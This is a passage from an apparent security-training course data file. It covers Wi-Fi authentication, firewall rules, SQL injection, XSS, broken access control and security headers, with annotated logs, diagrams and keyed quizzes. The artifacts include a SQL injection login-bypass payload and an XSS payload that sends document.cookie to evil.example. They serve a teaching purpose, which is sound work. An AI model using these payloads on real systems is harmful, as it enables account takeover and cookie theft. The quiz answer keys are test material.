      simple: { title: "Per-user auth", svg: `<svg viewBox="0 0 720 140" xmlns="http://www.w3.org/2000/svg"><rect x="60" y="35" width="160" height="70" fill="none" stroke="hsl(217 32% 30%)"/><text x="140" y="74" text-anchor="middle" fill="hsl(215 20% 65%)" font-family="monospace" font-size="14">CLIENT</text><line x1="220" y1="70" x2="280" y2="70" stroke="hsl(217 32% 30%)"/><polygon points="280,70 270,65 270,75" fill="hsl(217 32% 30%)"/><rect x="280" y="35" width="160" height="70" fill="none" stroke="hsl(142 76% 36%)"/><text x="360" y="74" text-anchor="middle" fill="hsl(142 76% 36%)" font-family="monospace" font-size="14">802.1X</text><line x1="440" y1="70" x2="500" y2="70" stroke="hsl(217 32% 30%)"/><polygon points="500,70 490,65 490,75" fill="hsl(217 32% 30%)"/><rect x="500" y="35" width="160" height="70" fill="none" stroke="hsl(217 32% 30%)"/><text x="580" y="74" text-anchor="middle" fill="hsl(215 20% 65%)" font-family="monospace" font-size="14">RADIUS</text></svg>` },
      artifact: {
        caption: "hostapd.conf + wpa_cli scan_results",
        type: "terminal",
        body: `# hostapd.conf (lobby AP)\nssid=CORP-GUEST\nwpa=2\nwpa_key_mgmt=WPA-PSK\nrsn_pairwise=CCMP\nwpa_passphrase=welcome2026!\n\n# wpa_cli scan_results (corp laptop, lobby)\nbssid / freq / sig / flags / ssid\naa:bb:cc:00:11:22  5180  -42  <span class="hl">[WPA2-EAP-CCMP][ESS]</span>    CORP-SECURE\naa:bb:cc:00:11:23  2412  -67  [WPA2-PSK-CCMP][ESS]   CORP-GUEST\n9e:44:11:02:ab:71  2412  -55  [WPA2-PSK-CCMP][ESS]   CORP-GUEST  <span class="err"># other bssid, same channel</span>`,
        notes: `<p><span class="an">Read</span>CORP-SECURE uses EAP — per-user credentials against RADIUS, the right design for staff. The third entry is suspicious: <strong>same SSID, different BSSID, stronger signal, same channel</strong> as the lobby AP — the shape of an evil twin waiting for auto-connect clients.</p>`,
      },
      recall: `Enterprise (802.1X/EAP) gives per-user identity; PSK is one shared secret for everyone. WPA3-SAE fixes the offline-guessing weakness of PSK handshakes. Verify BSSIDs before trusting a familiar SSID.`,
      quiz: [
        { q: "Which evidence in the scan makes an evil-twin AP plausible?", o: ["CORP-SECURE runs EAP with CCMP encryption", "A second CORP-GUEST BSSID on channel 1 with a stronger signal than the known lobby AP", "The lobby passphrase welcome2026! is dictionary-weak", "A -67 dBm signal level indicates packet loss"], a: 1, why: "Same SSID, unknown BSSID, same channel, stronger signal — clients may auto-roam to it. Passphrase weakness and signal level are unrelated to impersonation." },
        { q: "Why does WPA3-SAE resist offline dictionary attacks where WPA2-PSK does not?", o: ["SAE encrypts the passphrase with the AP's certificate before sending it", "SAE uses a Diffie-Hellman style exchange, so a captured handshake contains nothing an attacker can test guesses against offline", "SAE requires 802.1X authentication against a RADIUS server", "SAE mandates CCMP-256, which PSK networks cannot negotiate"], a: 1, why: "In WPA2-PSK, the 4-way handshake lets an attacker verify passphrase guesses offline; SAE's Dragonfly handshake binds each guess to an online exchange." },
        { q: "Your guest network uses a PSK printed on the lobby wall. What is the realistic limit of that design?", o: ["Guests cannot reach the internet through the NAT gateway", "Anyone holding the passphrase can decrypt captured guest traffic and impersonate the network to other guests", "The AP cannot enforce client isolation when PSK is enabled", "PSK networks are limited to CCMP-128 and WEP fallback"], a: 1, why: "With a known PSK, a captured handshake yields the pairwise keys, and running your own AP with the same SSID is trivial. Client isolation and CCMP still work fine under PSK." },
      ],
    },

    ],

    challenge: [
      { q: "An nftables chain gets a new ban rule today, yet the banned IP still opens SSH sessions. Read the chain and say why.", ctx: `chain input { type filter hook input priority 0; policy accept;\n  tcp dport 22 accept\n  tcp dport 22 ip saddr @banlist drop   # added today\n}`, o: ["nftables sets are only evaluated at daemon restart", "The accept above matches first — first-match-wins shadows the new drop", "nftables requires policy drop before any drop rule can fire", "The rule needs a meta l4proto tcp statement to parse the address set"], a: 1, why: "Same first-match semantics as iptables: the blanket accept precedes the drop, so the ban never applies. Reorder or narrow the accept." },
      { q: "A flat office /24 carries cardholder data, printers and guest laptops on one segment, and compliance flags it. Cheapest effective first step?", o: ["Buy a next-generation firewall and NAT all internal traffic", "Create a VLAN for cardholder systems and put an ACL-controlled L3 boundary in front of it", "Move the whole network to IPv6 link-local addressing", "Install host firewalls on the printers and guests only"], a: 1, why: "Segregate the sensitive zone and control the boundary — a VLAN plus an ACL'd L3 hop delivers most of the value without new hardware." },
      { q: "Your Suricata box runs this rule and it fires constantly during a scan, but nothing is ever blocked. Which single change delivers prevention?", ctx: `alert tcp $EXTERNAL_NET any -&gt; $HOME_NET 445 (msg:"SMBv1 attempt"; content:"|ff|SMB"; sid:9001;)`, o: ["Raise the rule's priority to 1 and severity to 1", "Move the sensor inline (IPS mode) on the path to the file servers", "Add nocase; and depth:0; to the content match", "Increase eve.json output verbosity and enable filestore"], a: 1, why: "An alerting sensor detects; only an inline deployment can drop. Rule metadata changes ranking, not capability." },
      { q: "A vendor IPsec tunnel builds, but traffic from vendor subnet 10.90.0.0/16 to your 10.30.0.0/16 never arrives. Most likely misconfiguration?", o: ["Mismatched ESP encryption algorithms between the gateways", "Traffic selectors on one or both ends omit 10.30.0.0/16 or 10.90.0.0/16", "IKE version mismatch preventing phase 1 completion", "NAT traversal disabled on the branch gateway"], a: 1, why: "An ESTABLISHED tunnel with no traffic is a selector problem — the INSTALLED line's subnets must cover both directions." },
      { q: "Corporate Wi-Fi uses one WPA2-PSK shared with 400 staff, and a departing contractor knows it. Fastest durable fix?", o: ["Rotate the PSK monthly and email it to all staff", "Move to 802.1X/EAP with per-user credentials against RADIUS", "Enable MAC address filtering on the controllers", "Disable SSID broadcast and enable PMF"], a: 1, why: "Per-user credentials make leaver revocation instant. PSK rotation and MAC filtering are speed bumps, not controls." },
    ],
  },

  /* ---------------- webapp ---------------- */
  {
    id: "webapp", title: "Web & Application Security", code: "APP",
    skill: "Read a request plus the code or template that handled it, and identify the injection, XSS or access-control flaw with the correct context-aware fix.",
    blurb: "Injection, XSS, broken access control and the headers/CSRF work that closes them.",
    tags: "owasp injection sqlinjection xss dom xss idor access control session csrf csp headers httponly samesite",
    subs: [

    {
      id: "injection", title: "OWASP & injection attacks", mins: 7,
      intro: `<p>Injection is untrusted input interpreted as code — SQL, OS commands, LDAP. One fix class covers it: keep data and code separated, preferably with parameterized statements whose escaping the driver owns. Input filters and string-replace helpers are fragile by comparison.</p>`,
      explain: `<div class="explain">
        <h4>The core problem</h4>
        <p>Injection happens when untrusted input is interpreted as code by an interpreter: SQL, an OS shell, LDAP, XPath. The vulnerable pattern is always the same: strings are concatenated into a statement, so input characters can change the statement's structure. The fix class is equally uniform: keep data and code separated at the boundary, so the interpreter receives values it cannot confuse with syntax.</p>
        <h4>How parameterized statements work</h4>
        <p>A prepared statement sends the query skeleton with placeholders (<code>?</code> or <code>:name</code>), then the values separately; the driver binds them as typed data. Quotes inside values are escaped by the driver, and a value can never terminate a string or append a clause. This is not input filtering. Malicious input is simply treated as data. Stored procedures help only when parameterized internally; dynamic SQL inside one reopens the hole.</p>
        <h4>The injection families</h4>
        <ul>
        <li>Classic SQLi: authentication bypass, UNION-based extraction, error-based leakage.</li>
        <li>Blind SQLi: no error surfaces, so data is inferred from boolean differences in responses or time delays (<code>SLEEP()</code>).</li>
        <li>Command injection: input reaches <code>system()</code>, <code>exec()</code> or shell invocations. Fix with argument arrays and allowlists, never string assembly.</li>
        <li>Second-order: stored input is concatenated later in a different code path, so encoding at write time does not cover it.</li>
        </ul>
        <h4>Mistakes and exam traps</h4>
        <ul>
        <li>Quote-doubling or hand-escaping input: misses numeric contexts, identifiers and ORDER BY positions, which cannot be parameterized. Validate those against an allowlist.</li>
        <li>Trusting the ORM: <code>raw()</code>, string-built ORDER BY, and dynamic table or column names bypass binding.</li>
        <li>WAFs as the primary fix: encodings slip past; parameterization is the durable control.</li>
        <li>Verbose database errors are an attacker's oracle: log server-side, return generic messages.</li>
        </ul>
      <p>Verification closes the loop: test with a benign payload that changes meaning visibly, such as a quote plus a tautology, and confirm in the driver's log that the query kept its structure with the payload bound as a value. Keep database accounts least-privileged so even a successful injection cannot drop tables or read other schemas, and disable stacked-query execution where the driver allows it.</p>
      </div>`,
      simple: { title: "Bind, don't concat", svg: `<svg viewBox="0 0 720 140" xmlns="http://www.w3.org/2000/svg"><rect x="60" y="35" width="160" height="70" fill="none" stroke="hsl(217 32% 30%)"/><text x="140" y="74" text-anchor="middle" fill="hsl(215 20% 65%)" font-family="monospace" font-size="14">INPUT</text><line x1="220" y1="70" x2="280" y2="70" stroke="hsl(217 32% 30%)"/><polygon points="280,70 270,65 270,75" fill="hsl(217 32% 30%)"/><rect x="280" y="35" width="160" height="70" fill="none" stroke="hsl(142 76% 36%)"/><text x="360" y="74" text-anchor="middle" fill="hsl(142 76% 36%)" font-family="monospace" font-size="14">PARAMS</text><line x1="440" y1="70" x2="500" y2="70" stroke="hsl(217 32% 30%)"/><polygon points="500,70 490,65 490,75" fill="hsl(217 32% 30%)"/><rect x="500" y="35" width="160" height="70" fill="none" stroke="hsl(217 32% 30%)"/><text x="580" y="74" text-anchor="middle" fill="hsl(215 20% 65%)" font-family="monospace" font-size="14">DATABASE</text></svg>` },
      artifact: {
        caption: "POST /login + mysql general log + the fix",
        type: "code",
        body: `# WAF log — the request\nPOST /login   user=admin'-- -   pass=anything\n\n# mysql general log — what the vulnerable code executes\n<span class="hl">SELECT * FROM users WHERE user='admin'-- -' AND pass='anything'</span>\n<span class="cm"># the comment swallows the rest; row 1 (admin) authenticates</span>\n\n# the fix — PDO prepared statement\n$stmt = $db-&gt;prepare('SELECT * FROM users WHERE user = ? AND pass = ?');\n$stmt-&gt;execute([$user, $pass]);`,
        notes: `<p><span class="an">Read</span>The payload closes the string early and comments out the predicate — the log shows the stray trailing quote <strong>inside the comment</strong>. The prepared version sends input as a bound value; the driver decides escaping, not string concatenation.</p>`,
      },
      diagram: { title: "Same query, two construction paths", svg: `<svg viewBox="0 0 720 200" xmlns="http://www.w3.org/2000/svg"><rect x="20" y="70" width="140" height="44" fill="none" stroke="hsl(217 32% 30%)"/><text x="90" y="97" text-anchor="middle" fill="hsl(215 20% 65%)" font-family="monospace" font-size="12">HTTP request</text><line x1="160" y1="92" x2="200" y2="70" stroke="hsl(217 32% 30%)"/><polygon points="200,70 189,71 194,79" fill="hsl(217 32% 30%)"/><rect x="200" y="30" width="210" height="50" fill="none" stroke="hsl(217 32% 30%)"/><text x="305" y="51" text-anchor="middle" fill="hsl(215 20% 65%)" font-family="monospace" font-size="12">string concatenation</text><text x="305" y="69" text-anchor="middle" fill="hsl(215 20% 65%)" font-family="monospace" font-size="11">user='admin'-- -'</text><rect x="200" y="110" width="210" height="50" fill="none" stroke="hsl(142 76% 36%)"/><text x="305" y="131" text-anchor="middle" fill="hsl(215 20% 65%)" font-family="monospace" font-size="12">prepared statement</text><text x="305" y="149" text-anchor="middle" fill="hsl(215 20% 65%)" font-family="monospace" font-size="11">user = ? (bound value)</text><line x1="410" y1="55" x2="470" y2="80" stroke="hsl(217 32% 30%)"/><polygon points="470,80 460,74 462,84" fill="hsl(217 32% 30%)"/><line x1="410" y1="135" x2="470" y2="104" stroke="hsl(217 32% 30%)"/><polygon points="470,104 462,100 461,110" fill="hsl(217 32% 30%)"/><rect x="470" y="70" width="150" height="44" fill="none" stroke="hsl(217 32% 30%)"/><text x="545" y="97" text-anchor="middle" fill="hsl(215 20% 65%)" font-family="monospace" font-size="12">database</text></svg>` },
      recall: `Injection = data interpreted as code. Prepared statements separate code from data at the driver level; concatenation cannot be rescued by filtering input.`,
      quiz: [
        { q: "In the artifact's mysql log line, why does the trailing quote from the payload not cause a syntax error?", o: ["MySQL strips unmatched quotes before parsing any statement", "The -- comment consumes it, along with the rest of the original predicate", "The database driver rewrites malformed queries before execution", "admin'-- - parses as a valid escaped identifier"], a: 1, why: "Everything after -- is a comment, including the leftover quote and the password predicate — that is exactly why the login succeeds." },
        { q: "A teammate 'fixes' the login injection by replacing every single quote with two quotes in user input. What residual risk remains?", o: ["None — doubling quotes is the complete fix for SQL injection", "Numeric contexts and clauses like ORDER BY inject without any quotes, and context-specific escaping is fragile", "Prepared statements become slower than manual escaping", "The rewrite corrupts every legitimate password containing a quote"], a: 1, why: "Quote-doubling only covers string contexts; identifiers, numeric literals and ORDER BY positions have different injection shapes. Bind parameters instead." },
        { q: "Which code path is still injectable despite the team 'using an ORM'?", o: ["Model.objects.filter(email=addr)", "$query-&gt;where('email', ':addr')", "$qb-&gt;raw('... WHERE name = ' . $name) — raw string building inside the ORM API", "cursor.execute('SELECT ... WHERE id = %s', (uid,))"], a: 2, why: "raw() passes the assembled string straight through; the other three bind parameters at the driver level." },
      ],
    },

    {
      id: "xss", title: "Cross-site scripting", mins: 6,
      intro: `<p>XSS is injection into the page's own language: HTML or JavaScript. Reflected comes off the request, stored off the database, DOM-based off client-side sinks like <code>innerHTML</code>. The fix is context-aware output encoding — HTML-escaping text nodes does nothing for an attribute or a JS string context.</p>`,
      explain: `<div class="explain">
        <h4>The three flavors</h4>
        <p>XSS injects attacker-controlled JavaScript into a victim's page, executing with the page's origin: its cookies, its DOM, and the ability to issue authenticated requests. Reflected: the payload arrives in the request (query, header) and the server echoes it unencoded. Stored: the payload persists in a profile field or comment and fires for every viewer, the highest-impact flavor. DOM-based: the vulnerability is client-side, where data from <code>location</code> or <code>postMessage</code> reaches a dangerous sink such as <code>innerHTML</code>, <code>eval</code> or <code>document.write</code>; the server never sees it.</p>
        <h4>Context-aware output encoding</h4>
        <p>Encoding must match the parser context where the data lands. HTML text body: escape <code>&lt;</code>, <code>&gt;</code> and <code>&amp;</code>. Inside an attribute: escape quotes as well (<code>htmlspecialchars(..., ENT_QUOTES)</code>) and quote the attribute. Inside a JavaScript string: JSON-encode, not HTML-escape. In a URL: percent-encode and validate the scheme, since <code>javascript:</code> is not a safe scheme. Encode at output, immediately before data enters its context; the same value may need different encodings in two places on one page.</p>
        <h4>Defenses in depth</h4>
        <ul>
        <li>Prefer <code>textContent</code> over <code>innerHTML</code>; sanitize with DOMPurify only when HTML is genuinely required.</li>
        <li>CSP with nonce- or hash-based <code>script-src</code> blocks injected inline scripts; <code>'unsafe-inline'</code> mostly voids that value.</li>
        <li><code>HttpOnly</code> keeps the session cookie out of <code>document.cookie</code>, but the script can still act as the user, so it limits theft, not compromise.</li>
        <li>Frameworks encode by default; risk returns at escapes like <code>dangerouslySetInnerHTML</code>.</li>
        </ul>
        <h4>Mistakes and exam traps</h4>
        <ul>
        <li>Encoding once at input: corrupts stored data and misses other contexts, including second-order DOM sinks.</li>
        <li>Server-side HTML-escaping as the fix for a DOM-XSS sink: wrong tool at the wrong layer.</li>
        <li>Exam trap: HttpOnly stops cookie exfiltration, not session action. The script can still transfer funds.</li>
        </ul>
      <p>Hunting for the flaw: trace every value that crosses from request or storage into markup, and classify the sink before choosing the encoding. Trust boundaries matter more than quotes: a payload that survives one context unencoded usually has a sibling path that does too, so fix the encoding policy per template, not the single reported parameter.</p>
      </div>`,
      simple: { title: "Encode at output", svg: `<svg viewBox="0 0 720 140" xmlns="http://www.w3.org/2000/svg"><rect x="60" y="35" width="160" height="70" fill="none" stroke="hsl(217 32% 30%)"/><text x="140" y="74" text-anchor="middle" fill="hsl(215 20% 65%)" font-family="monospace" font-size="14">DATA</text><line x1="220" y1="70" x2="280" y2="70" stroke="hsl(217 32% 30%)"/><polygon points="280,70 270,65 270,75" fill="hsl(217 32% 30%)"/><rect x="280" y="35" width="160" height="70" fill="none" stroke="hsl(142 76% 36%)"/><text x="360" y="74" text-anchor="middle" fill="hsl(142 76% 36%)" font-family="monospace" font-size="14">ENCODE</text><line x1="440" y1="70" x2="500" y2="70" stroke="hsl(217 32% 30%)"/><polygon points="500,70 490,65 490,75" fill="hsl(217 32% 30%)"/><rect x="500" y="35" width="160" height="70" fill="none" stroke="hsl(217 32% 30%)"/><text x="580" y="74" text-anchor="middle" fill="hsl(215 20% 65%)" font-family="monospace" font-size="14">PAGE</text></svg>` },
      artifact: {
        caption: "GET /search?q=... + template + served response",
        type: "log",
        body: `GET /search?q=&lt;img src=x onerror=fetch('//evil.example/?c='+document.cookie)&gt;\n\n# results.php — the template\n<span class="err">&lt;p&gt;Results for: &lt;?php echo $_GET['q']; ?&gt;&lt;/p&gt;</span>\n<span class="hl">&lt;p&gt;Results for: &lt;?php echo htmlspecialchars($_GET['q'], ENT_QUOTES); ?&gt;&lt;/p&gt;  # fix</span>\n\n# response body actually served (vulnerable version)\n&lt;p&gt;Results for: &lt;img src=x onerror=fetch('//evil.example/?c='+document.cookie)&gt;&lt;/p&gt;`,
        notes: `<p><span class="an">Read</span>The browser parses the echoed payload as markup because the server never encoded it — the <code>onerror</code> handler runs as page JavaScript with the victim's origin and cookies. <code>htmlspecialchars</code> fixes the HTML-text context; attribute and <code>innerHTML</code> sinks need their own encodings.</p>`,
      },
      diagram: { title: "Reflected XSS round trip", svg: `<svg viewBox="0 0 720 160" xmlns="http://www.w3.org/2000/svg"><rect x="20" y="60" width="140" height="44" fill="none" stroke="hsl(217 32% 30%)"/><text x="90" y="87" text-anchor="middle" fill="hsl(215 20% 65%)" font-family="monospace" font-size="12">victim opens link</text><line x1="160" y1="82" x2="200" y2="82" stroke="hsl(217 32% 30%)"/><polygon points="200,82 190,77 190,87" fill="hsl(217 32% 30%)"/><rect x="200" y="50" width="180" height="64" fill="none" stroke="hsl(142 76% 36%)"/><text x="290" y="76" text-anchor="middle" fill="hsl(215 20% 65%)" font-family="monospace" font-size="12">server echoes q</text><text x="290" y="96" text-anchor="middle" fill="hsl(215 20% 65%)" font-family="monospace" font-size="11">unescaped into HTML</text><line x1="380" y1="82" x2="420" y2="82" stroke="hsl(217 32% 30%)"/><polygon points="420,82 410,77 410,87" fill="hsl(217 32% 30%)"/><rect x="420" y="60" width="130" height="44" fill="none" stroke="hsl(217 32% 30%)"/><text x="485" y="87" text-anchor="middle" fill="hsl(215 20% 65%)" font-family="monospace" font-size="12">browser runs JS</text><line x1="550" y1="82" x2="590" y2="82" stroke="hsl(217 32% 30%)"/><polygon points="590,82 580,77 580,87" fill="hsl(217 32% 30%)"/><rect x="590" y="60" width="110" height="44" fill="none" stroke="hsl(217 32% 30%)"/><text x="645" y="87" text-anchor="middle" fill="hsl(215 20% 65%)" font-family="monospace" font-size="12">cookie exfil</text></svg>` },
      recall: `XSS = attacker JavaScript in the victim's origin. Encode by output context; HttpOnly limits cookie theft but not session actions; CSP script-src limits the blast radius.`,
      quiz: [
        { q: "How does the artifact's fix line change the page when the payload arrives?", o: ["The img tag still executes but the fetch is blocked by same-origin policy", "The payload renders as literal text — &lt;img ...&gt; appears on screen instead of becoming an element", "The cookie header is stripped from the response before rendering", "The query string is rejected with a 400 before the template runs"], a: 1, why: "htmlspecialchars turns &lt; into &lt;lt; in the HTML source, so the browser shows text instead of creating an element with a handler." },
        { q: "Setting HttpOnly on the session cookie: what changes about this payload's impact?", o: ["The fetch cannot fire — onerror requires cookie access", "document.cookie no longer returns the session ID, but the script can still act as the user from within the page", "The browser stops executing scripts in the response body", "HttpOnly prevents the payload from being reflected at all"], a: 1, why: "HttpOnly hides the cookie from JS, but same-origin script can still issue authenticated requests — the session is usable without being readable." },
        { q: "An audit finds document.getElementById('out').innerHTML = new URLSearchParams(location.search).get('name') in the app. Best fix?", o: ["Escape the value with htmlspecialchars before assigning it", "Assign to textContent instead, or sanitize only if HTML is genuinely required", "Add the app's domain to the CSP connect-src directive", "Move the script tag to the end of the body element"], a: 1, why: "textContent cannot create elements, killing the sink; server-side HTML-escaping is the wrong tool for a DOM-XSS sink, and connect-src governs outbound requests, not injection." },
      ],
    },

    {
      id: "authz", title: "Broken access control & session attacks", mins: 7,
      intro: `<p>Access control fails when the server trusts identifiers the client controls — object IDs, role flags, hidden URLs — or when session tokens are predictable or stealable. The rule: authenticate the user, then authorize the <strong>object</strong>, server-side, on every request.</p>`,
      explain: `<div class="explain">
        <h4>Authentication versus authorization</h4>
        <p>Authentication proves who the caller is; authorization decides what that caller may do to this object. Broken access control ranks at the top of the OWASP list because it is everywhere and because frameworks automate the first half and none of the second. The rule: authenticate the user, then authorize the object, server-side, on every request, including APIs, exports and anything a mobile app or SPA calls.</p>
        <h4>IDOR and its relatives</h4>
        <p>Insecure direct object reference: the endpoint takes a client-supplied identifier (<code>/api/invoice/1042</code>) and loads it with no ownership check, so walking sequential IDs reads other tenants' data. Horizontal escalation crosses tenants at the same role; vertical escalation reaches functions of a higher role. Function-level failures hide admin URLs or buttons behind the UI, but a direct request to a hidden endpoint must still be checked server-side.</p>
        <h4>Session management</h4>
        <ul>
        <li>Session identifiers: high-entropy CSPRNG values, never counters or timestamps. Predictable IDs turn hijacking into an enumeration exercise.</li>
        <li>Cookies: <code>Secure</code>, <code>HttpOnly</code>, <code>SameSite</code>; regenerate the ID at login to stop fixation.</li>
        <li>Tokens (JWT): validate signature, issuer, audience and expiry server-side. A signed claim is data, not a decision.</li>
        <li>Logout and password change must invalidate the server-side session, not just clear a cookie.</li>
        </ul>
        <h4>Mistakes and exam traps</h4>
        <ul>
        <li>Load-then-filter: fetch any row, then check ownership in application code. One forgotten path leaks. Scope the query itself so foreign IDs 404.</li>
        <li>Client-side role checks are UX; calling the API directly bypasses them entirely.</li>
        <li>Trusting referer headers, hidden fields or URL secrecy as authorization.</li>
        <li>Exam trap: 200 responses on foreign IDs in an access log are the IDOR signature. Follow the sequential IDs.</li>
        </ul>
      <p>Design pattern that scales: centralize the decision. A policy layer or middleware checks ownership and role before the handler runs, so no endpoint can forget, and tests cover the negative cases, meaning user A requests user B's object and expects 404. Log authorization failures where analysts can alert on them; a burst of foreign-ID 404s is someone enumerating your objects, and that signal is free if you log it.</p>
      </div>`,
      simple: { title: "Check the object", svg: `<svg viewBox="0 0 720 140" xmlns="http://www.w3.org/2000/svg"><rect x="60" y="35" width="160" height="70" fill="none" stroke="hsl(217 32% 30%)"/><text x="140" y="74" text-anchor="middle" fill="hsl(215 20% 65%)" font-family="monospace" font-size="14">LOGIN</text><line x1="220" y1="70" x2="280" y2="70" stroke="hsl(217 32% 30%)"/><polygon points="280,70 270,65 270,75" fill="hsl(217 32% 30%)"/><rect x="280" y="35" width="160" height="70" fill="none" stroke="hsl(217 32% 30%)"/><text x="360" y="74" text-anchor="middle" fill="hsl(215 20% 65%)" font-family="monospace" font-size="14">SESSION</text><line x1="440" y1="70" x2="500" y2="70" stroke="hsl(217 32% 30%)"/><polygon points="500,70 490,65 490,75" fill="hsl(217 32% 30%)"/><rect x="500" y="35" width="160" height="70" fill="none" stroke="hsl(142 76% 36%)"/><text x="580" y="74" text-anchor="middle" fill="hsl(142 76% 36%)" font-family="monospace" font-size="14">OWNER CHECK</text></svg>` },
      artifact: {
        caption: "invoice API (Flask) + access.log",
        type: "code",
        body: `@app.route('/api/invoice/&lt;int:inv_id&gt;')\n@login_required\ndef get_invoice(inv_id):\n    inv = db.session.get(Invoice, inv_id)   <span class="err"># loads any row: no owner check</span>\n    return jsonify(inv.to_dict())\n\n# access.log — same session, 90 seconds apart\n"GET /api/invoice/1041 HTTP/1.1" 200   <span class="cm"># own invoice</span>\n<span class="hl">"GET /api/invoice/1042 HTTP/1.1" 200   # another tenant's invoice — IDOR</span>\n"GET /api/invoice/1043 HTTP/1.1" 200\n\n# fix: scope the query itself, don't post-filter\ninv = Invoice.query.filter_by(id=inv_id, org_id=g.user.org_id).first_or_404()`,
        notes: `<p><span class="an">Read</span>The endpoint authenticates but never authorizes: <code>db.session.get()</code> returns any tenant's row. The fix moves ownership <strong>into the query</strong>, so a foreign ID 404s instead of loading-and-filtering.</p>`,
      },
      recall: `Authorization is per-object, per-request, server-side. Predictable or missing session bindings turn a single phish into account takeover; client-side checks are UX, not security.`,
      quiz: [
        { q: "Which property of the access.log excerpt distinguishes IDOR from normal use?", o: ["Three requests in 90 seconds exceed the API rate limit", "Sequential invoice IDs returned 200 to a session that owns only one of them", "The requests arrived over HTTP/1.1 rather than HTTP/2", "Status 200 proves the session was fully authenticated"], a: 1, why: "Walking sequential IDs with 200s is the IDOR signature; rate limits and protocol versions say nothing about ownership." },
        { q: "A web app issues session IDs by incrementing a counter at login. What is the concrete attack?", o: ["CSRF forces the counter to roll back between logins", "An attacker predicts or enumerates other users' session IDs and hijacks those sessions directly", "The session store grows unbounded and exhausts memory", "TLS termination strips the session cookie from forwarded requests"], a: 1, why: "Predictable identifiers make session hijacking an enumeration exercise; use a CSPRNG with sufficient entropy." },
        { q: "Where must the 'may this role do this' decision live?", o: ["In the JavaScript SPA, checked before each route change to save round trips", "Server-side on every request; client-side checks are UX, not security", "In a signed JWT claim, since signatures cannot be forged", "In the reverse proxy, keyed on the session cookie's first byte"], a: 1, why: "Anything evaluated only in the browser can be bypassed by calling the API directly; signed claims still require server-side evaluation of who may do what." },
      ],
    },

    {
      id: "hardening", title: "Secure headers, CSRF & secure coding", mins: 6,
      intro: `<p>Response headers are cheap, durable controls: CSP constrains script sources, HSTS forces HTTPS, cookie attributes bind sessions to TLS and same-site requests. CSRF is the server-side complement — state-changing endpoints must verify intent, not just receive a cookie.</p>`,
      explain: `<div class="explain">
        <h4>Why headers carry so much value</h4>
        <p>Response headers are controls configured once at the edge that keep working on every page, including the ones you forget. CSP constrains which scripts may run and is the backstop that turns an XSS into broken markup. HSTS forces HTTPS for future visits. Cookie attributes bind the session to TLS and same-site contexts. They are cheap, testable with <code>curl -sI</code>, and gradeable by scanners.</p>
        <h4>The core set</h4>
        <ul>
        <li><code>Content-Security-Policy</code>: start with <code>default-src 'self'</code> and allow scripts only by nonce or hash. <code>'unsafe-inline'</code> lets any injected script run and defeats most of the protection.</li>
        <li><code>Strict-Transport-Security</code>: <code>max-age=31536000</code> plus <code>includeSubDomains</code>. A <code>max-age=0</code> actively deletes the browser's enforcement state, the opposite of enforcing it.</li>
        <li>Cookies: <code>Secure; HttpOnly; SameSite=Lax</code> (or <code>Strict</code>). <code>None</code> only for genuine cross-site needs, always with <code>Secure</code>.</li>
        <li><code>X-Frame-Options</code> or CSP <code>frame-ancestors</code> against clickjacking; <code>Referrer-Policy</code> to limit leakage.</li>
        </ul>
        <h4>CSRF mechanics</h4>
        <p>The browser attaches cookies automatically to any request to the cookie's domain, whatever page initiates it. That ambient authority is what CSRF abuses: a forged form on another origin posts to <code>/transfer</code> and arrives fully authenticated. Defenses: an unpredictable per-session token submitted with every state-changing request; <code>SameSite=Lax/Strict</code> cookies; verifying Origin or Referer only as a secondary check, since Origin can be absent and is client-influenced.</p>
        <h4>Mistakes and exam traps</h4>
        <ul>
        <li>SameSite=None without tokens reopens forged cross-site posts.</li>
        <li>GET endpoints that change state: any link, prefetcher or image tag can trigger them.</li>
        <li>Version-revealing headers (<code>Server</code>, <code>X-Powered-By</code>) widen recon; strip them.</li>
        <li>Exam trap: HSTS is enforced by the browser only after the first HTTPS response delivers it; the first visit is still downgradable.</li>
        </ul>
      <p>Rollout order matters: add headers in report-only or permissive modes first, watch for breakage, then tighten. CSP is iterative because inline handlers and legacy scripts violate strict policies; use the report-only header and its reporting endpoint to build the allowlist before enforcing. SameSite changes likewise break embedded partners silently, so stage them with a compatibility window and notify integration owners before the change ships.</p>
      </div>`,
      simple: { title: "Header controls", svg: `<svg viewBox="0 0 720 140" xmlns="http://www.w3.org/2000/svg"><rect x="60" y="35" width="160" height="70" fill="none" stroke="hsl(217 32% 30%)"/><text x="140" y="74" text-anchor="middle" fill="hsl(215 20% 65%)" font-family="monospace" font-size="14">HSTS</text><line x1="220" y1="70" x2="280" y2="70" stroke="hsl(217 32% 30%)"/><polygon points="280,70 270,65 270,75" fill="hsl(217 32% 30%)"/><rect x="280" y="35" width="160" height="70" fill="none" stroke="hsl(142 76% 36%)"/><text x="360" y="74" text-anchor="middle" fill="hsl(142 76% 36%)" font-family="monospace" font-size="14">CSP</text><line x1="440" y1="70" x2="500" y2="70" stroke="hsl(217 32% 30%)"/><polygon points="500,70 490,65 490,75" fill="hsl(217 32% 30%)"/><rect x="500" y="35" width="160" height="70" fill="none" stroke="hsl(217 32% 30%)"/><text x="580" y="74" text-anchor="middle" fill="hsl(215 20% 65%)" font-family="monospace" font-size="14">COOKIES</text></svg>` },
      artifact: {
        caption: "curl -sI https://app.corp.io",
        type: "terminal",
        body: `HTTP/1.1 200 OK\nServer: nginx/1.18.0\nX-Powered-By: PHP/7.4.3\nSet-Cookie: sid=b31f...; Path=/\n<span class="hl">Content-Security-Policy: default-src 'self'; script-src 'self' 'unsafe-inline'</span>\nX-Frame-Options: SAMEORIGIN\n<span class="err">Strict-Transport-Security: max-age=0</span>`,
        notes: `<p><span class="an">Read</span>Three findings: the session cookie lacks <code>Secure; HttpOnly; SameSite</code>; <code>'unsafe-inline'</code> defeats most of CSP's XSS value; and <code>max-age=0</code> tells browsers to <strong>drop</strong> their HSTS state — the opposite of enforcing it. The version headers just widen recon.</p>`,
      },
      recall: `Headers: CSP with nonces, HSTS with real max-age, cookies with Secure/HttpOnly/SameSite. CSRF: per-session unpredictable tokens on state-changing requests.`,
      quiz: [
        { q: "In the artifact response, which single header change most reduces XSS impact for this app?", o: ["Remove the Server and X-Powered-By headers to hide versions", "Replace 'unsafe-inline' with nonces or hashes in the script-src directive", "Switch X-Frame-Options from SAMEORIGIN to DENY", "Raise the HSTS max-age from 0 to 31536000"], a: 1, why: "With 'unsafe-inline', any injected inline script executes; nonces/hashes block it while keeping the framework working. The other changes help other problems." },
